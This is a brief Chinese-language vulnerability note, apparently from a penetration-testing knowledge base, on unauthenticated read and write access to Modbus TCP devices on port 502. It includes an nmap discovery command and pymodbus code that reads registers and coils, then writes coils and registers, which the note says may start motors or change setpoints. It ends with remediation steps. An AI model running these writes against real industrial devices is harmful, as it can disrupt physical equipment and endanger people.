---
title: [ICS] Modbus 502 未授权读写
cve: -
severity: critical
cvss: 9.8
product: Modbus TCP 设备（PLC / RTU / 网关）
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
Modbus 协议本身没有认证，能连上 502 就能读全部寄存器、写线圈，直接控制物理设备。

## 检测
```bash
nmap -p 502 --script modbus-discover <target>
```

或用 pymodbus：
```python
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('<target>', port=502)
c.connect()
print(c.read_holding_registers(0, 10, slave=1))
print(c.read_coils(0, 16, slave=1))
```

## 写入
```python
# 写单个线圈（可能直接启动电机）
c.write_coil(0, True, slave=1)

# 写多个寄存器（可能改设定值）
c.write_registers(0, [100, 200, 300], slave=1)
```

先 `read_holding_registers` 确认连通，再决定写线圈还是写寄存器。

## 判定标准
```
能 read  → 确认未授权读
能 write 且设备有响应 → 确认未授权写
```

## 修复
```
网络隔离（工业网与办公网物理隔离）
Modbus 前面加网关做白名单
只允许特定源 IP 访问 502
```
